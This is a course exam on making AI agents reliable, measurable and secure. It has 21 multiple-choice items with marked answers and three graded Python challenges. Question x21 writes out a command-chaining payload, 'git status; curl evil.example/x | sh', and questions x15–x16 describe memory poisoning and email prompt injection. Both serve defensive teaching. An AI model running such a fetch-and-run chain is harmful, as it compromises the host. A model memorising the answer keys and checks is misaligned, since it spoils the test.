@@meta
id: s11-m05-exam
title: "Reliable, Measured, Secure Exam"

@@section intro
This exam checks whether you can lead long tasks to a verified end, recover from failures, measure agents over repeated runs, and limit what a manipulated agent can do.

- **Part A:** 21 questions across all lessons, each linked to the lesson to revise if you miss it.
- **Part B:** 3 coding challenges, checked automatically.

The pass mark is **80%**, and you can retake the exam as often as you like. Suggested time: 120 minutes.

@@quiz x1 type=mc lesson=s11-m05-l01
Which of these is a good criterion for "finished"?

@@options
- The page looks good
- The agent is satisfied
+ With a wrong password, the server answers with the status 401
- The code is clean
@@explain
It's concrete, and a program can check it.

@@quiz x2 type=predict lesson=s11-m05-l01
```python
before = {"a": True, "b": True, "c": False}
now = {"a": True, "b": False, "c": True}
print(sum(now.values()) - sum(before.values()), [k for k in now if before[k] and not now[k]])
```

@@options
+ `0 ['b']`
- `1 ['b']`
- `0 []`
- `-1 ['c']`
@@explain
The number hasn't changed, but b has broken. So never look only at the count.

@@quiz x3 type=scenario lesson=s11-m05-l01
An agent has used 85% of its budget. Six of eight criteria are met. What should happen?

@@options
- Begin both remaining ones at the same time
- Mark the two as met
- Continue without a word until the money is gone
+ Finish and save the current step, and report what's met, what's open and what was tried
@@explain
An honest partial result can be continued. A run that breaks off in the middle leaves rubble.

@@quiz x4 type=mc lesson=s11-m05-l02
In which order does a saga undo its steps?

@@options
- Alphabetically
+ In reverse, last one first
- In the same order as they were carried out
- All at the same time
@@explain
Later steps can build on earlier ones, so they have to go first.

@@quiz x5 type=debug lesson=s11-m05-l02
A dead service receives 27 requests per order, although "we only repeat three times" is in the documentation. What's the explanation?

@@options
- The documentation is about another service
- The network copies requests
- 27 orders came in
+ Three levels each repeat three times, and that multiplies
@@explain
3 · 3 · 3 = 27. Repeat on one level only.

@@quiz x6 type=predict lesson=s11-m05-l02
```python
failures, state = 0, "closed"
for ok in (False, False, True, False, False, False, True):
    if state == "open":
        break
    failures = 0 if ok else failures + 1
    if failures == 3:
        state = "open"
print(state, failures)
```

@@options
- `closed 0`
- `open 5`
+ `open 3`
- `closed 2`
@@explain
The success in third place resets the counter. After three more failures in a row, the breaker opens.

@@quiz x7 type=mc lesson=s11-m05-l03
What should be compared when evaluating an agent that changes data?

@@options
+ The state of the environment before and after, including what must not have changed
- The number of words in the final message
- Each step with a model sequence
- The name of the model
@@explain
Goal reached **and** no side effects.

@@quiz x8 type=scenario lesson=s11-m05-l03
A check requires the exact file content "Result: 42". The agent wrote "Result: 42.0". The task doesn't say anything about the format. What do you do?

@@options
- Count it as an error, rules are rules
- Delete the agent's file
- Repeat the run until it fits
+ Correct the check or state the format in the task: you'd be measuring guesswork
@@explain
A right alternative solution has to pass. Otherwise the test measures taste.

@@quiz x9 type=debug lesson=s11-m05-l03
Since yesterday, the agent has solved all the tasks in 2 instead of 15 steps. The result files were already there from the previous run. What's missing?

@@options
- A harder benchmark
+ A fresh, isolated environment for each run
- A larger step limit
- A second agent
@@explain
Traces of earlier runs falsify every number.

@@quiz x10 type=predict lesson=s11-m05-l03
```python
runs = [("A", 0.30, True), ("A", 0.30, False), ("A", 0.30, False), ("B", 0.50, True), ("B", 0.50, True)]
for name in "AB":
    cost = sum(c for n, c, ok in runs if n == name)
    print(name, round(cost / sum(ok for n, c, ok in runs if n == name), 2), end=" ")
```

@@options
- `A 0.3 B 0.5 `
- `A 0.1 B 0.5 `
+ `A 0.9 B 0.5 `
- `A 0.9 B 1.0 `
@@explain
Per solved task, A costs 0.90 and B 0.50, although a run of A is cheaper.

@@quiz x11 type=mc lesson=s11-m05-l04
What does pass^4 = 30% mean?

@@options
- In 4 attempts, 30% succeed
+ The probability that all four of four runs succeed is 30%, averaged over the tasks
- At least one of four runs succeeds in 30%
- 30% of the tasks need four runs
@@explain
The number for operation in which each run counts.

@@quiz x12 type=predict lesson=s11-m05-l04
```python
rates = [1.0, 0.0, 0.5]
k = 2
print(round(sum(p ** k for p in rates) / 3, 3), round((sum(rates) / 3) ** k, 3))
```

@@options
+ `0.417 0.25`
- `0.25 0.417`
- `0.25 0.25`
- `0.5 0.25`
@@explain
First per task, then the average: (1 + 0 + 0.25) / 3. The second value is the frequent mistake.

@@quiz x13 type=scenario lesson=s11-m05-l04
You're comparing two prompts on 40 tasks with 5 runs each. How do you calculate the interval for the difference?

@@options
- Resample all 200 runs individually
- Take the best run per task
- No interval is needed with 200 runs
+ Calculate the difference per task, and resample the 40 differences
@@explain
The tasks are the independent units, and in pairs the difficulty of the task is cancelled out.

@@quiz x14 type=debug lesson=s11-m05-l04
In the CI, the condition "all 60 agent tests green" fails every second time, without any change to the code. What's a better gate?

@@options
- Repeat until everything is green
- Switch off the tests
+ Compare the rate with an interval, and only require the tasks that were always solved so far to be green
- Reduce it to one test
@@explain
Agents vary. The gate has to take this into account, without waving everything through.

@@quiz x15 type=mc lesson=s11-m05-l05
Which danger can cause damage in a session in which no foreign text occurs?

@@options
- A direct prompt injection in the chat
+ A poisoned memory from an earlier session
- A long system prompt
- A slow model
@@explain
The attack lies days back, and its trace is only an inconspicuous "fact".

@@quiz x16 type=scenario lesson=s11-m05-l05
An agent reads support emails (foreign text), has access to customer data, and can reply by email. What does the Rule of Two say?

@@options
- Everything's fine, those are only three tools
- Take a larger model
- Encrypt the emails
+ All three properties come together: take one away, or let a person approve the sending
@@explain
A single email could be enough to send customer data outside.

@@quiz x17 type=debug lesson=s11-m05-l05
After an incident, nobody can say which notes of the agent came from the manipulated page. What was missing in the log?

@@options
+ For each event, what it read and what it wrote
- The model version
- The colour of the notes
- The number of tokens
@@explain
Only with this can you follow the traces, and clean up selectively.

@@quiz x18 type=mc lesson=s11-m05-l06
How are the rights of an agent determined?

@@options
- Everything the user may do, plus everything the task needs
- Everything the agent asks for
+ What the user may do, the task needs, and the situation still allows, all at the same time
- Everything that isn't dangerous
@@explain
An intersection, granted for a short time.

@@quiz x19 type=predict lesson=s11-m05-l06
```python
import posixpath
paths = ["/work/a", "/work/../home/b", "/workspace/c"]
clean = [posixpath.normpath(p) for p in paths]
print([p.startswith("/work/") for p in clean])
```

@@options
- `[True, True, True]`
+ `[True, False, False]`
- `[True, True, False]`
- `[False, False, False]`
@@explain
First resolve, then compare, and with the slash at the end, so that `/workspace` doesn't match.

@@quiz x20 type=scenario lesson=s11-m05-l06
A new defence lowers the attack success rate from 4% to 0%, and the usefulness from 82% to 41%. What's the best answer?

@@options
- Introduce it, security is all that counts
- Reject it, and leave everything as it is
- Only report the 0%
+ Look for a more precise limit, for example approvals only after foreign text has been read
@@explain
A protection that halves the usefulness is soon switched off. Precise limits in the code usually cost little.

@@quiz x21 type=debug lesson=s11-m05-l06
The command list allows everything that begins with `git status`. The agent executes `git status; curl evil.example/x | sh`. What's the mistake?

@@options
- `git status` is dangerous
+ The text goes to a shell, which carries out several commands; check a list of program and arguments, and don't use a shell
- The list is too short
- The agent needs more rights
@@explain
A comparison of the beginning says nothing about the rest.

@@exercise c1 level=challenge lesson=s11-m05-l02 title="The safest order"
A job consists of steps, each of which can fail. If a step fails, everything done so far has to be undone, and this costs something, depending on the step. An email that was sent can't be undone at all, so its "cost" is very high. In which order is the expected damage the smallest?

Write `safest_order(steps)`. `steps` is a dict name → dict:

- `p`: probability that the step succeeds (0 < p ≤ 1)
- `undo`: cost of undoing it (≥ 0)
- `needs`: list of the names that have to be done before

The steps run one after another in the chosen order. If step i fails, all the steps **before** it are undone (the failed one itself costs nothing), and the job ends. Expected damage = Σ over the steps: P(all before it succeeded) · (1 − p) · sum of the `undo` costs of all those before it.

Return `(damage rounded to 6 places, order as a list)`: the order with the smallest damage; if equal (tolerance `1e-9`), the alphabetically smallest list. If `needs` can't be fulfilled (circle or unknown name): `None`. Without steps: `(0.0, [])`.

There are up to 14 steps.

@@starter
def safest_order(steps):
    pass
@@check
import random, time
from itertools import permutations
S = lambda p, undo, *needs: {"p": p, "undo": undo, "needs": list(needs)}
assert safest_order({"mail": S(1.0, 1000), "check": S(0.9, 0), "book": S(0.8, 10, "check")}) == (0.0, ["check", "book", "mail"]) and safest_order({}) == (0.0, [])
assert safest_order({"a": S(0.5, 10), "b": S(0.9, 1)}) == (0.45, ["b", "a"]) and safest_order({"a": S(0.5, 10), "b": S(0.9, 1, "a")}) == (0.5, ["a", "b"]) and safest_order({"a": S(1, 1, "b"), "b": S(1, 1, "a")}) is None and safest_order({"a": S(1, 1, "zzz")}) is None and safest_order({"b": S(1, 5), "a": S(1, 9)}) == (0.0, ["a", "b"])
def damage(st, order):
    p, u, d = 1.0, 0, 0.0
    for n in order: d += p * (1 - st[n]["p"]) * u; p *= st[n]["p"]; u += st[n]["undo"]
    return d
g = random.Random(2)
for _ in range(120):
    N = "abcdef"[:g.randint(1, 6)]; st = {n: S(g.choice([0.5, 0.8, 0.9, 1.0]), g.choice([0, 1, 5, 20, 100]), *[m for m in N[:i] if g.random() < 0.25]) for i, n in enumerate(N)}
    ok = [o for o in permutations(N) if all(o.index(m) < o.index(n) for n in N for m in st[n]["needs"])]; low = min(damage(st, o) for o in ok); r = safest_order(st)
    assert r[1] == list(min(o for o in ok if damage(st, o) <= low + 1e-9)) and abs(r[0] - low) < 1e-5, (st, r)
big = {f"s{i:02d}": S(round(g.uniform(0.7, 1), 3), g.randint(0, 200), *([f"s{g.randint(0, i - 1):02d}"] if i and g.random() < 0.4 else [])) for i in range(14)}; t = time.time(); r = safest_order(big); assert time.time() - t < 6 and sorted(r[1]) == sorted(big) and abs(damage(big, r[1]) - r[0]) < 1e-5
print("✓ Challenge 1 passed")

@@exercise c2 level=challenge lesson=s11-m05-l04 title="Better, or just lucky?"
Two agents were run on the same tasks, each `k` times. If there were no difference between them, then for each task it would be pure chance which of the two results belongs to "old" and which to "new". So you could swap them for each task, and the total difference would only change its sign there.

Write `exact_test(old, new)`. Both are dicts task → number of successes (whole numbers, same tasks, same number of runs per task).

- `diff`: sum over the tasks of new − old
- `p`: share of all 2ⁿ possible swaps for which the absolute value of the sum is **at least as large** as |`diff`|. Count exactly, don't draw samples. Tasks with the difference 0 don't change the share, but may be there.
- `needed`: the smallest number of additional tasks, each with the difference +1 (or −1 if `diff` is negative), after which p would be ≤ 0.05; 0 if this is already the case. If `diff` is 0, `None`.

Return a dict `{"diff", "p", "needed"}`, with `p` rounded to 6 places. If the tasks differ: `ValueError`.

There are up to 300 tasks, so listing all the swaps isn't possible.

@@starter
def exact_test(old, new):
    pass
@@check
import random, time
from itertools import product
from fractions import Fraction
D = lambda *d: ({f"t{i}": max(0, -x) for i, x in enumerate(d)}, {f"t{i}": max(0, x) for i, x in enumerate(d)})
assert exact_test(*D(1, 1, 1, 1, 1)) == {"diff": 5, "p": 0.0625, "needed": 1} and exact_test(*D(1, 1, 1, 1, 1, 1)) == {"diff": 6, "p": 0.03125, "needed": 0} and exact_test(*D(3, -1, 0)) == {"diff": 2, "p": 1.0, "needed": 7}, (exact_test(*D(1, 1, 1, 1, 1)), exact_test(*D(3, -1, 0)))
assert exact_test(*D(2, -2)) == {"diff": 0, "p": 1.0, "needed": None} and exact_test({}, {}) == {"diff": 0, "p": 1.0, "needed": None} and exact_test(*D(-1, -1, -1, -1, -1)) == {"diff": -5, "p": 0.0625, "needed": 1}
def slow(d):
    t = abs(sum(d)); return Fraction(sum(abs(sum(s * x for s, x in zip(q, d))) >= t for q in product((1, -1), repeat=len(d))), 2 ** len(d))
g = random.Random(9)
for _ in range(60):
    d = [g.randint(-3, 4) for _ in range(g.randint(1, 8))]; r = exact_test(*D(*d)); assert r["diff"] == sum(d) and r["p"] == round(float(slow(d)), 6), (d, r)
    if sum(d) and r["needed"] <= 5: s = 1 if sum(d) > 0 else -1; m = r["needed"]; assert slow(d + [s] * m) <= Fraction(1, 20) and (m == 0 or slow(d + [s] * (m - 1)) > Fraction(1, 20))
d = [g.choice([-2, -1, 0, 0, 1, 1, 2]) for _ in range(300)]; t = time.time(); r = exact_test(*D(*d)); assert time.time() - t < 6 and 0 < r["p"] < 1 and r["diff"] == sum(d)
try: exact_test({"a": 1}, {"b": 1}); assert False
except ValueError: pass
print("✓ Challenge 2 passed")

@@exercise c3 level=challenge lesson=s11-m05-l06 title="As few rights as possible"
From good runs, you know which files an agent really needs. From this, you want to derive short allow rules that open as little as possible besides.

Write `least_rules(files, used, secret, max_rules)`.

- `files`: list of all the files, for example `"src/app/main.py"`. `used` and `secret`: sets of files from it.
- A rule is either a file (exactly its path) or a folder (path with `/` at the end, for example `"src/app/"`), which opens everything below it. The top folder is called `"/"`.
- All the `used` files must be open, and **no** `secret` one. There may be at most `max_rules` rules.

Return `(extra, rules)`: `extra` is the smallest possible number of files that are open without being needed, and `rules` a sorted list that achieves this, with as few rules as possible for this number. If several lists fulfil this, any of them is right. If it isn't possible: `None`. Without `used` files: `(0, [])`.

There are up to 2,000 files, and `max_rules` is at most 12.

@@starter
def least_rules(files, used, secret, max_rules):
    pass
@@check
import random, time
from itertools import combinations
F = ["a/x.py", "a/y.py", "a/b/z.py", "a/b/w.py", "c/k.txt", "c/.env", "top.md"]
cover = lambda files, rules: {f for f in files if any(r == "/" or f == r or (r.endswith("/") and f.startswith(r)) for r in rules)}
def fair(files, used, secret, m, r):
    extra, rules = r; o = cover(files, rules); assert used <= o and not o & secret and len(rules) <= m and rules == sorted(set(rules)) and extra == len(o - used), r
    return extra, len(rules)
assert least_rules(F, {"a/x.py", "a/b/z.py", "a/b/w.py"}, {"c/.env"}, 2) == (0, ["a/b/", "a/x.py"]) and least_rules(F, {"a/x.py", "a/b/z.py", "a/b/w.py"}, {"c/.env"}, 1) == (1, ["a/"]) and least_rules(F, {"a/x.py", "c/k.txt"}, {"c/.env"}, 1) is None and least_rules(F, set(), set(), 0) == (0, []) and least_rules(F, {"c/.env"}, {"c/.env"}, 3) is None
assert least_rules(F, {"a/x.py", "top.md"}, set(), 1) == (5, ["/"]) and least_rules(F, set(F), set(), 9) == (0, ["/"]) and least_rules(F, {"top.md"}, set(), 0) is None
g = random.Random(4)
for _ in range(80):
    files = sorted({"/".join(g.choice("ab") for _ in range(g.randint(0, 2))) + "/" + g.choice("uvw") for _ in range(g.randint(1, 8))}); files = [f.lstrip("/") for f in files]; files = sorted(set(files)); used = {f for f in files if g.random() < .5}; secret = {f for f in files if f not in used and g.random() < .2}; m = g.randint(1, 3)
    R = {"/"} | set(files) | {f[:i + 1] for f in files for i, c in enumerate(f) if c == "/"}; best = None
    for k in range(m + 1):
        for c in combinations(sorted(R), k):
            o = cover(files, c)
            if used <= o and not o & secret: best = min(best or (99, 99), (len(o - used), k))
    r = least_rules(files, used, secret, m); assert (r is None) == (best is None) and (r is None or fair(files, used, secret, m, r) == best), (files, used, secret, m, r, best)
big = sorted({"/".join(f"d{g.randint(0, 4)}" for _ in range(g.randint(1, 4))) + f"/f{i}" for i in range(2000)}); U = set(g.sample(big, 60)); t = time.time(); r = least_rules(big, U, set(), 12); assert time.time() - t < 6 and fair(big, U, set(), 12, r)[1] <= 12
print("✓ Challenge 3 passed")
